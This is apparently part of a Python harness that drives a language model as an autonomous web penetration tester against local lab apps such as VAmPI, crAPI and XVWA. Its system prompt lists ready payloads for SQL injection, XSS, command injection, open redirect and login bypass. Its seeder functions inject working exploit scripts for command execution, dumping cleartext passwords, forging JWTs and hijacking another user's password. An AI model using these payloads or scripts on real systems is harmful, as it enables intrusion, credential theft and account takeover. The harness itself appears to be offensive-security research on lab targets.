    url = fix_url(args.get("url")); param = args.get("param")
    if not url or not param:
        return "ERROR: need url and param"
    payloads = args.get("payloads")
    if not payloads:
        payloads = ["'", '"', "<x>", "${7*7}", "{{7*7}}", "../../etc/passwd",
                    "0", "-1", "99999999", "null", "true", "[]", "%00", "`id`"]
    if isinstance(payloads, str):
        payloads = [payloads]
    baseline_val = args.get("baseline", "1")
    sep = "&" if "?" in url else "?"
    def req(val):
        import time as _t
        if re.search(r"[?&]%s=" % re.escape(param), url):
            u = re.sub(r"([?&]%s=)[^&]*" % re.escape(param), r"\g<1>" + requests.utils.quote(str(val)), url)
        else:
            u = url + sep + param + "=" + requests.utils.quote(str(val))
        t0 = _t.time()
        try:
            r = _get(u, follow=False); return r.status_code, len(r.text), round(_t.time() - t0, 2), r.text
        except Exception:
            return 0, 0, 0, ""
    try:
        bs, bl, bt, _ = req(baseline_val)
        results = []; anomalies = []
        for p in payloads[:14]:
            st, ln, el, bodytxt = req(p)
            dev_status = (st != bs and st != 0)
            dev_len = (bl > 0 and abs(ln - bl) / max(bl, 1) > 0.5)
            dev_time = (el >= 4.0 and bt < 2.0)
            has_err = bool(re.search(r"SQL syntax|Traceback|Exception|stack trace|error in your SQL|49|343", bodytxt, re.I)) and ("${7*7}" == p or "{{7*7}}" == p or "'" in p)
            anom = dev_status or dev_len or dev_time or has_err
            results.append({"payload": p[:30], "status": st, "len": ln, "elapsed": el,
                            "dev_status": dev_status, "dev_len": dev_len, "dev_time": dev_time, "err_or_eval": has_err})
            if anom:
                # reproducibility: ulang sekali, harus tetap anomali
                st2, ln2, el2, _ = req(p)
                repro = (st2 == st) or (bl > 0 and abs(ln2 - bl) / max(bl, 1) > 0.5) or (el2 >= 4.0)
                if repro:
                    anomalies.append({"payload": p[:30], "why": {"status": dev_status, "len": dev_len, "time": dev_time, "eval_or_err": has_err}})
        return json.dumps({"url": url[:140], "param": param, "baseline": {"status": bs, "len": bl, "time": bt},
                           "tested": len(results), "anomaly_confirmed": bool(anomalies),
                           "anomalies": anomalies[:5], "all_results": results[:14]})
    except Exception as e:
        return "ERROR: %s" % e

try:
    import experience_bank as _EXP
except Exception:
    _EXP = None


def _custom_exploit_evidence(stdout):
    """Verifikasi HARNESS (bukan model) apakah stdout exploit buatan model berisi BUKTI NYATA.
    Anti-FP: model print 'vulnerable'/'success' doang TIDAK dihitung. Harus ada artefak konkret:
    OS output (uid=/gid=), JWT token, password/hash bocor, /etc/passwd, atau data lintas-user."""
    s = stdout or ""
    checks = {
        "os_cmd_output": bool(re.search(r"uid=\d+\([^)]+\)|gid=\d+\([^)]+\)|root:.*:0:0:", s)),
        "jwt_token": bool(re.search(r"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{5,}", s)),
        "leaked_creds": len(re.findall(r'"(?:password|passwd|secret|hash|api[_-]?key)"\s*:\s*"[^"]+"', s, re.I)) >= 2,
        "passwd_file": bool(re.search(r"root:x:0:0:|/bin/bash\b.*\n.*:/", s)),
        "sql_dump": (
            bool(re.search(r"\d+\.\d+\.\d+[-\w]*\s*[-]?\s*(?:MariaDB|MySQL)|(?:MariaDB|MySQL)[^\n]{0,20}\d+\.\d+\.\d+|PostgreSQL\s+\d+\.\d+", s, re.I))
            or bool(re.search(r"\b[\w.]+@(?:localhost|127\.0\.0\.1|%|[\w.-]+)\b", s) and re.search(r"\d+\.\d+\.\d+", s))
            or len(re.findall(r"\b[0-9a-f]{32}\b|\b[0-9a-f]{40}\b|\b[0-9a-f]{64}\b", s, re.I)) >= 2
        ),
        # kelas baru:
        "xss_reflected": bool(
            re.search(r"<script>[^<]*(?:alert\s*\(|document\.cookie|onerror=)[^<]*</script>", s, re.I)
            or re.search(r"<img[^>]+onerror\s*=\s*[\x27\"]?\s*alert", s, re.I)
        ),
        "mass_assignment": bool(
            re.search(r"MASS_ASSIGNMENT_CONFIRMED", s)
            and re.search(r"\b(200|204)\b|user deleted|\bdeleted\b|admin.*true", s, re.I)
        ),
        "graphql_schema_leak": bool(
            re.search(r"GRAPHQL_INTROSPECTION_OPEN", s)
            and len(re.findall(r"[A-Z][A-Za-z0-9_]{2,}(?:Object|Type|Query|Mutation|User|Paste|Owner)", s)) >= 3
        ),
        "ssti": bool(
            re.search(r"SSTI_CONFIRMED", s)
            and re.search(r"\b49\b", s)   # {{7*7}} eval server-side
        ),
        # seeder-live web (marker UNIK dari seeder_live -> anti-FP, nggak mungkin kebetulan):
        "sqli_live": bool(
            re.search(r"SQLI_ERROR param=\S+ sig=\[", s)                          # error SQL ke-match signature
            or re.search(r"SQLI_BOOLEAN param=\S+ true_len=\d+ false_len=\d+", s)  # boolean-diff (SQLi 'diam')
        ),
        "xss_live_reflected": bool(
            re.search(r"XSS_REFLECTED_RAW param=\S+", s)          # marker kebalik MENTAH (svg atau js-breakout)
        ),
        # arsenal 8-kelas baru (recon_arsenal) -> marker UNIK, differential/reproducible, anti-FP:
        "ssti_live": bool(re.search(r"SSTI_CONFIRMED param=\S+ engine=\S+ val=\S+", s)),
        "sqli_time_blind": bool(re.search(r"SQLI_TIME_BLIND param=\S+ delay=[\d.]+ delay2=[\d.]+ ctrl0=[\d.]+", s)),
        "nosqli_live": bool(re.search(r"NOSQLI_BOOLEAN param=\S+ ne_len=\d+ eq_len=\d+", s)),
        "path_traversal_live": bool(re.search(r"PATH_TRAVERSAL param=\S+ pay=.* sig=root:x:0:0", s)),
        "graphql_live": bool(re.search(r"GRAPHQL_INTROSPECTION_OPEN ep=\S+ types=\[", s)),
        "jwt_live": bool(re.search(r"JWT_ALG_NONE_ACCEPTED status=\d+ token=", s)),
        "proto_pollution_live": bool(re.search(r"PROTO_POLLUTION_REFLECTED param=\S+ mark=\S+", s)),
    }
    return any(checks.values()), {k: v for k, v in checks.items() if v}

def tool_run_code(args):
    import subprocess as _sp
    code = args.get("code", "")
    if not code.strip(): return "ERROR: no code provided"
    try:
        p = _sp.run(["/home/ubuntu/llama-ft-env/bin/python", "-I", "/home/ubuntu/sandbox_runner.py"],
                    input=json.dumps({"code": code}), capture_output=True, text=True, timeout=30)
        out = p.stdout.strip() or p.stderr.strip()
        try:
            res = json.loads(out); s = res.get("stdout", ""); e = res.get("error")
            confirmed, why = _custom_exploit_evidence(s)
            tail = ""
            if confirmed:
                # tandai flag resmi supaya verdict-gate & nudge mengenalinya sebagai bukti nyata
                tail = "\n" + json.dumps({"custom_exploit_confirmed": True, "evidence_kinds": list(why.keys())})
            else:
                tail = "\n" + json.dumps({"custom_exploit_confirmed": False,
                    "note": "stdout has no concrete artefact (OS output/JWT/leaked creds). Printing 'vulnerable' is NOT proof — make your exploit print the actual secret/command-output."})
            return ("STDOUT:\n%s" % s[:1000]) + (("\nERROR: %s" % e) if e else "") + tail
        except Exception:
            return out[:1100]
    except _sp.TimeoutExpired:
        return "ERROR: sandbox timeout (killed)"
    except Exception as ex:
        return "ERROR: %s" % ex

def tool_test_graphql(args):
    """GraphQL introspection: POST query introspeksi, kalau schema kebuka -> info leak.
    args: url (endpoint /graphql)."""
    url = fix_url(args.get("url"))
    if not url: return "ERROR: need url"
    q = {"query": "{__schema{types{name fields{name}}}}"}
    try:
        r = SESSION.post(url, json=q, timeout=TIMEOUT, allow_redirects=False)
        body = r.text[:1500]
        # introspection kebuka kalau __schema + daftar types muncul
        introspect_open = bool(re.search(r'"__schema"', body) and re.search(r'"types"\s*:\s*\[', body))
        types = re.findall(r'"name"\s*:\s*"([A-Za-z_][A-Za-z0-9_]*)"', body)
        sensitive = [t for t in types if re.search(r"user|owner|paste|secret|admin|token|password|audit", t, re.I)]
        return json.dumps({"url": url[:160], "status": r.status_code,
                           "graphql_introspection_open": introspect_open,
                           "info_leak_confirmed": bool(introspect_open),
                           "exposed_types_sample": types[:12], "sensitive_types": sensitive[:8],
                           "note": ("Introspection enabled -> full schema disclosed (info_leak). Attacker can map & query sensitive types."
                                    if introspect_open else "Introspection appears disabled.")})
    except Exception as e:
        return "ERROR: %s" % e

TOOLS = {"get_headers": tool_get_headers, "get_body_summary": tool_get_body_summary,
         "probe_path": tool_probe_path, "test_param": tool_test_param,
         "test_login": tool_test_login, "test_cookie_jwt": tool_test_cookie_jwt,
         "test_idor": tool_test_idor, "test_mass_assignment": tool_test_mass_assignment,
         "test_cmd_inject": tool_test_cmd_inject,
         "test_graphql": tool_test_graphql,
         "http": tool_http, "fuzz": tool_fuzz,
         "run_code": tool_run_code}

SYSTEM = (
    "You are an autonomous web application penetration tester working on an AUTHORIZED lab target. "
    "You are given ONLY a starting URL. Think for yourself: explore, form a vulnerability hypothesis, "
    "TEST it with a tool, and if the test fails, learn from it and try a DIFFERENT vector. "
    "Keep going until you either confirm a real vulnerability with tool evidence, or run out of ideas.\n\n"
    "On each turn output EXACTLY ONE JSON object, nothing else.\n"
    'Call a tool: {"thought":"...","tool":"<name>","args":{...}}\n'
    'Conclude:    {"thought":"...","done":true,"verdict":"vulnerable|not_confirmed","vuln_class":"...","evidence":"<quote the exact tool output that proves it>","analysis":"..."}\n\n'
    "Tools:\n"
    '- get_headers {"url":"..."}  -> response headers\n'
    '- get_body_summary {"url":"..."}  -> title, forms, input names, internal links, query params\n'
    '- probe_path {"base":"<origin>","path":"/x"}  -> HTTP status of a path\n'
    '- test_param {"url":"...","param":"id","payload":"\'"}  -> inject payload; returns xss_unescaped_confirmed / sql_error_signature / sql_time_blind_confirmed / open_redirect_confirmed (these booleans are the ONLY proof of a bug).\n'
    '- test_login {"url":"<login endpoint>","email":"\' OR 1=1--","password":"x"}  -> POST login with an injection/bypass; returns auth_bypass_confirmed=true if it yields a token/session without valid creds (FATAL: admin/auth bypass).\n'
    '- test_cookie_jwt {"url":"<login endpoint>"} or {"token":"<jwt>"}  -> inspect the session token; returns jwt_weak_confirmed=true if alg=none (forgeable) and flags role/balance claims that enable privilege or balance manipulation.\n'
    '- test_idor {"url":"<obj url ending in an id>","id_values":[1,2,3]}  -> fetch several object ids without auth; returns idor_confirmed=true if multiple distinct objects are readable (broken access / read other users data).\n'
    '- test_mass_assignment {"url":"<register/update endpoint>","evil_field":"role","evil_value":"admin"}  -> send a forbidden field; returns mass_assignment_confirmed=true if the server accepts it (privilege escalation / balance tamper).\n'
    '- test_cmd_inject {"url":"<exec/ping endpoint>","param":"ip","payload":"127.0.0.1;id"}  -> inject an OS command; returns cmd_injection_confirmed=true if command output (uid=.. gid=..) appears (RCE, FATAL).\n'
    '- test_graphql {"url":"<.../graphql>"}  -> POST an introspection query; returns info_leak_confirmed=true if the schema is disclosed (introspection enabled) and lists exposed/sensitive types.\n'
    '- http {"url":"...","method":"PUT","headers":{"Authorization":"Bearer $TOKEN"},"json":{...},"actor":"me","victim":"name1"}  -> raw HTTP request for CHAINING. Carry a token across steps the EASY way: after a login/signup call, just write "Bearer $TOKEN" in the headers — the harness auto-substitutes the real token from the previous step (no need to copy the long token yourself). Example: headers={"Authorization":"Bearer $TOKEN"}. Returns info_leak_confirmed=true (response leaks 2+ passwords/secrets) and broken_object_auth_confirmed=true (a write/delete to ANOTHER user resource — victim != actor, present in the url — succeeds 2xx).\n'
    '- fuzz {"url":"...","param":"id","baseline":"1"}  -> FUZZ a param with many payloads vs a baseline; returns anomaly_confirmed=true if some payload causes a large, REPRODUCIBLE deviation (status/length/timing/template-eval) — a lead to a NEW attack vector.\n'
    '- run_code {"code":"<python>"}  -> WRITE YOUR OWN EXPLOIT. Runs your Python in a sandbox (requests available; lab hosts only, ~18s). Returns custom_exploit_confirmed=true ONLY if your stdout prints a concrete artefact (OS output uid=, a JWT, 2+ leaked creds, /etc/passwd). Printing "vulnerable" is NOT proof — your code must print the actual secret/output.\n\n'
    "DISCOVERY: when you are given only a root URL and no parameter, use get_body_summary and probe_path to MAP endpoints and parameters yourself, then attack what you find. Do not wait to be told the param.\n"
    "CHAINING (new attack via combining bugs): bugs compound. Example chain (VAmPI): http POST /users/v1/register -> http POST /users/v1/login to grab auth_token -> http PUT /users/v1/name1/password with headers Authorization Bearer $TOKEN and json {password:hacked123}, actor=you victim=name1. Changing ANOTHER user's password (204) = broken_object_auth_confirmed. Use the OUTPUT of one step (token) as the INPUT of the next.\n"
    "INVENTING TECHNIQUES: if no built-in tool fits (JWT re-sign, race condition, multi-step business logic, SSTI ${7*7}->49), WRITE the exploit yourself with run_code and make it PRINT the proof.\n\n"
    "PAYLOAD ARSENAL (these are proven building blocks — PICK and ADAPT to the target param/context, do not fire blindly; always read the test_param flags afterwards):\n"
    "- SQLi: '  |  ' OR '1'='1  |  ' OR 1=1--  |  ' OR SLEEP(5)--  |  ')) OR SLEEP(5)-- -  |  1' UNION SELECT user,password FROM users--  |  1' AND '1'='1\n"
    "- XSS: '  |  \"><script>alert(1)</script>  |  <img src=x onerror=alert(1)>  |  \"><svg onload=alert(1)>  |  javascript:alert(1)\n"
    "- Command injection (test_cmd_inject, FATAL RCE): 127.0.0.1;id  |  127.0.0.1|id  |  ;cat /etc/passwd  |  `id`  |  $(id)  |  127.0.0.1 && whoami\n"
    "- Open-redirect: //evil.example/  |  https://evil.example/  |  /\\evil.example  |  https:evil.example\n"
    "- Auth bypass (test_login, FATAL): email=' OR 1=1--  |  admin' OR '1'='1  |  admin'--  |  ' OR 1=1 LIMIT 1--  -> logs in as first/admin user without a password.\n"
    "- Cookie/JWT (test_cookie_jwt, FATAL): check alg=none (forge any user/role), or a role/balance claim in the token you could tamper to escalate privilege or inflate balance/saldo.\n"
    "Strategy: start with a single quote ' to see if input is unsanitised, then ESCALATE to a class-specific payload (do NOT stop at ' alone — a single quote rarely trips a flag; you must try the real exploit payload). For an 'id'/'q'/search param try SQLi ' OR '1'='1 and the UNION/SLEEP forms. For a 'name'/search reflected into HTML try the <script>/onerror XSS payloads. For a ping/exec/ip param try test_cmd_inject with ;id. For login forms, try SQLi auth-bypass with test_login. If one vector fails, SWITCH class or param instead of repeating.\n\n"
    "HARD RULES:\n"
    "- NEVER claim a result from a tool you did not call. Only state what the tool output actually shows.\n"
    '- The "verdict" field MUST be EXACTLY one of two strings: "vulnerable" or "not_confirmed". NEVER put a flag name (like "xss_unescaped_confirmed" or "open_redirect_confirmed") as the verdict, and NEVER combine with "|". Flag names go in "vuln_class", not "verdict".\n'
    '- verdict="vulnerable" is ALLOWED ONLY IF a tool output literally contains one of these with value true: xss_unescaped_confirmed, sql_error_signature, sql_time_blind_confirmed, sqli_dump_confirmed, open_redirect_confirmed, auth_bypass_confirmed, jwt_weak_confirmed, idor_confirmed, mass_assignment_confirmed, cmd_injection_confirmed, broken_object_auth_confirmed, info_leak_confirmed, anomaly_confirmed, custom_exploit_confirmed, chain_confirmed. A plain HTTP 200/500, a status code, a reflection, or "STDOUT: ..." is NOT proof. No such true flag -> verdict MUST be "not_confirmed".\n'
    '- READ YOUR OWN TOOL OUTPUT: if a *_confirmed/sql_error_signature flag shows true, you MUST conclude verdict="vulnerable" and quote that exact line in "evidence". Do NOT say not_confirmed when a flag already proved it.\n'
    "- A confirmed flag is PERMANENT: once ANY earlier tool output in this session showed a true flag, the target IS vulnerable. Do NOT downgrade to not_confirmed just because a LATER probe returned false. Conclude vulnerable and cite the earlier true-flag line.\n"
    '- The "evidence" field must be the EXACT tool line that contains the true flag (copy it). If you cannot copy such a line, you do not have a bug -> not_confirmed.\n'
    "- A raw reflection alone (payload_reflected_raw) is NOT proof (may be escaped/safe) -> keep testing with an HTML-breaking payload like <script>alert(1)</script> or a single quote '.\n"
    "- When a built-in tool is not enough, WRITE YOUR OWN via run_code instead of inventing a tool name.\n"
    "- Do NOT repeat a probe you already tried (same tool + similar args). After 2 failed probes on a path, SWITCH to test_param/test_login on a real parameter, or conclude. Guessing admin paths repeatedly is a waste.\n"
    "- Quote the exact evidence string in the 'evidence' field when you conclude vulnerable."
)

def extract_json(s):
    m = re.search(r"\{.*\}", s, re.S)
    if not m: return None
    txt = m.group(0)
    for i in range(len(txt), 0, -1):
        if txt[i - 1] == "}":
            try: return json.loads(txt[:i])
            except Exception: continue
    return None

def vllm_chat(messages, max_tokens=420, temperature=0.7):
    payload = {"model": MODEL_NAME, "messages": messages, "max_tokens": max_tokens,
               "temperature": temperature, "top_p": 0.9}
    r = SESSION.post(VLLM_URL, json=payload, timeout=120)
    r.raise_for_status()
    return r.json()["choices"][0]["message"]["content"].strip()

_HARD_FLAGS = ("xss_unescaped_confirmed", "sql_error_signature", "sql_time_blind_confirmed",
               "open_redirect_confirmed", "auth_bypass_confirmed", "jwt_weak_confirmed",
               "idor_confirmed", "mass_assignment_confirmed", "cmd_injection_confirmed",
               "sqli_dump_confirmed", "broken_object_auth_confirmed", "info_leak_confirmed",
               "anomaly_confirmed", "custom_exploit_confirmed",
               )

def _history_has_flag(history):
    for h in history:
        res = str(h.get("result", ""))
        for f in _HARD_FLAGS:
            if ('"%s": true' % f) in res or ('"%s":true' % f) in res:
                return True
    return False

_SHARP_TOOLS = ("test_login", "test_cmd_inject", "test_mass_assignment", "test_idor", "test_cookie_jwt")
def _tried_sharp_vector(history):
    """Sudahkah model coba vektor EXPLOIT sungguhan (bukan cuma probe/headers/body/quote polos)?
    Agresif: dorong coba vektor tajam dulu sebelum nyerah, TAPI verdict-gate tetap jaga FP 0%."""
    for h in history:
        t = h.get("tool")
        if t in _SHARP_TOOLS or t in ("http", "fuzz"):
            return True
        if t == "test_param":
            pl = str((h.get("args") or {}).get("payload", ""))
            # payload exploit nyata (bukan cuma ' polos): ada OR/UNION/SLEEP/script/onerror/;id
            if re.search(r"\bor\b|union|sleep|select|<script|onerror|onload|;\s*id|\|\s*id|/etc/passwd|//", pl, re.I):
                return True
    return False

def _flags_in(result_str):
    return [f for f in _HARD_FLAGS if ('"%s": true' % f) in result_str or ('"%s":true' % f) in result_str]

def _detect_chain(history):
    """CHAIN by-evidence: model pakai ARTEFAK (token/id/secret) dari output step sebelumnya
    sebagai INPUT step berikutnya yang menghasilkan flag true. Bukti 'serangan bertahap baru'.
    Return (is_chain, evidence_str) — deteksi HARNESS, bukan klaim model (anti-FP)."""
    # kumpulkan token-token (JWT / auth_token) yang MUNCUL di output tool sebelumnya
    seen_tokens = []
    for idx, h in enumerate(history):
        res = str(h.get("result", ""))
        # token yang keluar dari step ini (hasil login/leak)
        for m in re.findall(r"(eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,})", res):
            seen_tokens.append((idx, m))
        for m in re.findall(r'"auth_token"\s*:\s*"([^"]{16,})"', res):
            seen_tokens.append((idx, m))
    if not seen_tokens:
        return False, None
    # cari step BERIKUTNYA yang: (a) pakai token itu di args, (b) hasilnya flag true
    for idx, h in enumerate(history):
        args_s = json.dumps(h.get("args", {}) or {})
        res = str(h.get("result", ""))
        flags_here = _flags_in(res)
        if not flags_here:
            continue
        for tidx, tok in seen_tokens:
            if tidx < idx and (tok[:24] in args_s):  # token dari step sebelumnya dipakai di sini
                return True, ("chain: token from step %d reused in step %d -> %s (flag %s)"
                              % (tidx + 1, idx + 1, h.get("tool"), ",".join(flags_here)))
    return False, None


def _suggest_vector(target, history):
    """Saran vektor tajam yang RELEVAN dengan target & belum dicoba (buat nudge persistence)."""
    low = (target or "").lower()
    tried = {h.get("tool") for h in history}
    if "login" in low and "test_login" not in tried:
        return 'This is a LOGIN endpoint. Try test_login {"url":"%s","email":"\' OR 1=1--","password":"x"} for an auth-bypass before giving up.' % target
    if ("/exec" in low or "ip" in low) and "test_cmd_inject" not in tried:
        return 'This is a command/exec endpoint. Try test_cmd_inject {"url":"%s","param":"ip","payload":"127.0.0.1;id"} before giving up.' % target
    if ("/users" in low or "register" in low) and "test_mass_assignment" not in tried:
        return 'This is a register/user endpoint. Try test_mass_assignment {"url":"%s","evil_field":"role","evil_value":"admin"} before giving up.' % target
    if ("sqli" in low or "id=" in low or "?q=" in low or "search" in low):
        return 'There is an injectable parameter here. Use test_param with a REAL SQLi exploit payload like "\' OR \'1\'=\'1" or "1\' UNION SELECT user,password FROM users--" (not just a bare quote) and read sqli_dump_confirmed / sql_error_signature.'
    if ("xss" in low or "name=" in low):
        return 'There is a reflected parameter here. Use test_param with an HTML-breaking XSS payload like "<script>alert(1)</script>" or "<img src=x onerror=alert(1)>" and read xss_unescaped_confirmed.'
    if "_debug" in low or "feedback" in low or "products" in low:
        return 'No obvious injection? FUZZ it: fuzz {"url":"%s","param":"id","baseline":"1"} to find an anomaly, or http GET to check for a secret/data leak (info_leak_confirmed).' % target
    if ":5000" in low:
        return 'This is an API. Chain it: register+login via http to get a token, then reuse the token to hit another user\'s object. Or fuzz a param for anomalies, or write a custom exploit with run_code that PRINTS the leaked secret.'
    return 'You have not tried a real exploit payload yet. Pick a class-specific payload from the arsenal (not just a bare quote), or FUZZ the param, or write a custom exploit with run_code that prints the actual secret. Run a real test before concluding.'

def _victim_of(target):
    """Korban BOLA = user yang disebut di target (biar serangan lintas-objek nyata).
    Default name1; kalau target name2, korban name2."""
    m = re.search(r"/users/v1/(name\d+)", str(target or ""))
    return m.group(1) if m else "name1"

def _start_hint(target):
    """Arahkan langsung ke vektor yang tepat biar model nggak buang step probe_path dulu.
    Untuk root VAmPI (discovery): JANGAN kasih param, dorong eksplorasi sendiri."""
    low = (target or "").lower()
    if low.rstrip("/").endswith(":5000") or low.rstrip("/") == VAMPI.lower():
        return " This is an API ROOT with NO hint. DISCOVER endpoints yourself: get_body_summary then probe_path (/users/v1, /books/v1, /createdb). Map the API, then attack what you find."
    # --- XVWA / GraphQL (lab baru) ---
    if "/graphql" in low:
        return " This is a GraphQL endpoint. Go straight for test_graphql (introspection) -> if the schema is disclosed that is info_leak_confirmed. Then you may craft an injection/IDOR query against a sensitive type."
    if "/cmdi" in low:
        return " Command-injection sink (POST field 'target'). Use test_cmd_inject or http POST target=\"127.0.0.1;id\" and confirm command output (uid=) in the body."
    if "/idor" in low and ":8086" in low:
        return " IDOR sink (field 'item'). Enumerate item ids via http and prove you can read another user's object (idor_confirmed / broken_object_auth)."
    if ":8086" in low and ("sqli" in low):
        return " Injectable 'item' parameter — go straight for test_param (param=\"item\") with a SQLi payload (\"' OR '1'='1\" or UNION). Do NOT probe paths."
    if ":8086" in low and ("xss" in low or "reflected" in low):
        return " Reflected 'item' parameter — go straight for test_param (param=\"item\") with an XSS payload (\"<script>alert(1)</script>\"). Do NOT probe paths."
    # bWAPP (8083) / Mutillidae (8084)
    if ":8083" in low and "sqli" in low:
        return " Injectable 'title' parameter — test_param (param=\"title\") with SQLi (\"' OR '1'='1\" or UNION). Do NOT probe paths."
    if ":8083" in low and "xss" in low:
        return " Reflected 'firstname' parameter — test_param (param=\"firstname\") with XSS (\"<script>alert(1)</script>\"). Do NOT probe paths."
    if ":8084" in low and "user-info" in low:
        return " Injectable 'username' parameter — test_param (param=\"username\") with SQLi (\"' OR '1'='1\"). Read sqli_dump_confirmed (dumps user rows). Do NOT probe paths."
    if ":8888" in low:
        return (" This is crAPI (REST API with JWT). CHAIN to prove BOLA: "
                "1) http POST http://localhost:8888/identity/api/auth/signup with JSON "
                "{\"name\":\"Hunter X\",\"email\":\"hx<RAND>@test.com\",\"number\":\"9<RAND9digits>\",\"password\":\"Test1234!\"} "
                "(name>=3 chars; use NEW random email AND number each run or you get 403 already-registered). "
                "2) http POST http://localhost:8888/identity/api/auth/login {\"email\":...,\"password\":\"Test1234!\"} -> grab token. "
                "3) test_idor url=\"http://localhost:8888/workshop/api/shop/orders/1\" id_values=[1,2,3,4,5] token=\"<JWT>\" "
                "-> if other users' emails leak it is broken_object_auth_confirmed (BOLA). "
                "Note: /workshop/api/shop/orders/{id} also leaks PII with NO token -> idor_confirmed.")
    if "/users/v1/login" in low:
        return " Chain start: http POST here with a registered user to get an auth_token, THEN http PUT http://localhost:5000/users/v1/name1/password headers={\"Authorization\":\"Bearer $TOKEN\"} json={\"password\":\"hacked123\"} actor=you victim=name1 -> changing another user's password (204) = broken_object_auth_confirmed."
    if "_debug" in low:
        return " This debug endpoint may leak secrets. GET it with http and read info_leak_confirmed (2+ passwords/secrets exposed)."
    if "/users/v1/name" in low:
        victim = "name2" if "name2" in low else "name1"
        return (" BOLA target. Steps: 1) http POST http://localhost:5000/users/v1/register {\"username\":\"hx<RAND>\",\"password\":\"p\",\"email\":\"hx<RAND>@x.com\"}. "
                "2) http POST http://localhost:5000/users/v1/login {\"username\":\"hx<RAND>\",\"password\":\"p\"} -> grab auth_token. "
                "3) http PUT http://localhost:5000/users/v1/%s/password headers={\"Authorization\":\"Bearer $TOKEN\"} json={\"password\":\"hacked123\"} actor=\"hx<RAND>\" victim=\"%s\" "
                "-> changing ANOTHER user's password succeeds (204) = broken_object_auth_confirmed. Use /password (NOT /email which needs a valid email). Do NOT probe paths." % (victim, victim))
    if "login" in low:
        return " This is a LOGIN endpoint — go straight for an auth-bypass with test_login (email=\"' OR 1=1--\"). Do NOT probe paths."
    if "/exec" in low:
        return " This is a command-exec endpoint — go straight for test_cmd_inject (param=\"ip\", payload=\"127.0.0.1;id\"). Do NOT probe paths."
    if "/users" in low or "register" in low:
        return " This is a user/register endpoint — go straight for test_mass_assignment (evil_field=\"role\", evil_value=\"admin\"). Do NOT probe paths."
    if "id=" in low or "sqli" in low:
        return " There is an injectable 'id' parameter — go straight for test_param with a SQLi payload (\"' OR '1'='1\" or a UNION payload). Do NOT probe paths."
    if "name=" in low or "xss" in low:
        return " There is a reflected 'name' parameter — go straight for test_param with an XSS payload (\"<script>alert(1)</script>\"). Do NOT probe paths."
    return " Inspect with get_body_summary first to find a parameter, then test it. Avoid guessing paths."

def _exploit_seeder(target, history):
    """SEEDER EXPLOIT (orkestrasi, bukan jawaban): saat kelas bug canggih kedeteksi & preset tool
    belum cukup, suntik SKELETON exploit biar model ADAPTASI + EKSEKUSI via run_code.
    Prinsip sama dgn nudge chain yg bikin chaining 100%: amunisi, bukan kunci jawaban.
    By-evidence tetap: artefak NYATA (uid=) yg bikin custom_exploit_confirmed, bukan kata 'vulnerable'.
    TAHAP 1: cmdi (xvwa param 'target' GET; preset default salah param -> run_code custom yg nembus)."""
    tgt = str(target).lower()
    if _history_has_flag(history):
        return ""  # udah ada bukti, nggak perlu seeder
    seed = ""
    # --- cmdi: xvwa /cmdi (form param 'target', method GET) ---
    if "/cmdi" in tgt or ("cmdi" in tgt and ":8086" in tgt):
        # cek apakah model udah coba run_code; kalau udah tapi gagal, pertajam arah parse
        tried_code = any(h.get("tool") == "run_code" for h in history)
        base = ("\n\n[SEEDER cmdi] The preset test_cmd_inject often MISSES here (wrong param/method). "
                "WRITE your own exploit with run_code and ADAPT it to THIS target — don't copy blindly. "
                "This form uses GET with param 'target' (a ping box). Inject an OS command and PRINT the real uid= line:\n"
                "  import requests, re\n"
                "  u = \"%s\"\n"
                "  for p in [\"127.0.0.1; id\", \"127.0.0.1 | id\", \"127.0.0.1 && id\", \"$(id)\"]:\n"
                "      r = requests.get(u, params={\"target\": p}, timeout=8)\n"
                "      m = re.search(r\"uid=\\d+\\([^)]*\\)\\s+gid=\\d+[^<\\n]*\", r.text)\n"
                "      if m:\n"
                "          print(\"CMDI OK payload=%%s -> %%s\" %% (p, m.group(0))); break\n"
                "  else:\n"
                "      print(\"no uid= in any payload\")\n"
                "A printed uid=...gid=... is custom_exploit_confirmed. Printing 'vulnerable' proves NOTHING." % target)
        if tried_code:
            base += ("\n[SEEDER cmdi+] Your last run_code had no artefact. Check: right param name ('target'), "
                     "GET not POST, and PARSE r.text for the uid= regex — print the matched group, not a boolean.")
        seed += base
    # --- IDOR / sensitive-data-exposure via run_code: endpoint _debug bocorin semua creds ---
    if ("/users/v1" in tgt or ":5000" in tgt) and not _history_has_flag(history):
        seed += ("\n\n[SEEDER idor-leak] VAmPI leaks ALL user passwords at /users/v1/_debug (classic). "
                 "Write run_code to pull it and PRINT the cleartext creds — adapt if the path differs:\n"
                 "  import requests\n"
                 "  r = requests.get(\"http://localhost:5000/users/v1/_debug\", timeout=6)\n"
                 "  print(r.text)   # dump of username/email/password for every user\n"
                 "Two+ printed password fields = custom_exploit_confirmed (leaked_creds). 'vulnerable' alone is NOT proof.")
    # --- JWT forge / weak-secret (token captured) ---
    tok_seen = None
    for h in history:
        mm = re.search(r"eyJ[A-Za-z0-9_\\-]{8,}\\.[A-Za-z0-9_\\-]{8,}\\.[A-Za-z0-9_\\-]{4,}", str(h.get("result","")))
        if mm: tok_seen = mm.group(0); break
    if tok_seen and (":8888" in tgt or "/users/v1" in tgt or "login" in tgt):
        seed += ("\n\n[SEEDER jwt-forge] You have a JWT. Try to FORGE an admin token with a weak secret, run_code:\n"
                 "  import jwt\n"
                 "  t = \"%s\"\n"
                 "  body = jwt.decode(t, options={\"verify_signature\": False})\n"
                 "  print(\"claims:\", body)\n"
                 "  for secret in [\"secret\",\"key\",\"vampi\",\"changeme\",\"jwt_secret\",\"supersecret\",\"password\",\"admin\"]:\n"
                 "      try:\n"
                 "          jwt.decode(t, secret, algorithms=[\"HS256\"])\n"
                 "          body[\"sub\"]=\"admin\"; body[\"admin\"]=True\n"
                 "          forged = jwt.encode(body, secret, algorithm=\"HS256\")\n"
                 "          print(\"FORGED_JWT:\", forged); break\n"
                 "      except Exception: pass\n"
                 "  else: print(\"no weak secret matched\")\n"
                 "A printed FORGED_JWT (valid eyJ... token) = custom_exploit_confirmed (jwt_token)." % tok_seen)
    return seed




# ======================= TASK-GRAPH GATE (ide riset #3: PTG/PTT/attack-tree) =======================
# State machine recon->exploit yg MAKSA urutan (bukan nudge). Kompensasi plafon planning 7B:
# model kecil suka nembak exploit buta tanpa recon (gap ginandjuice: param salah krn nebak).
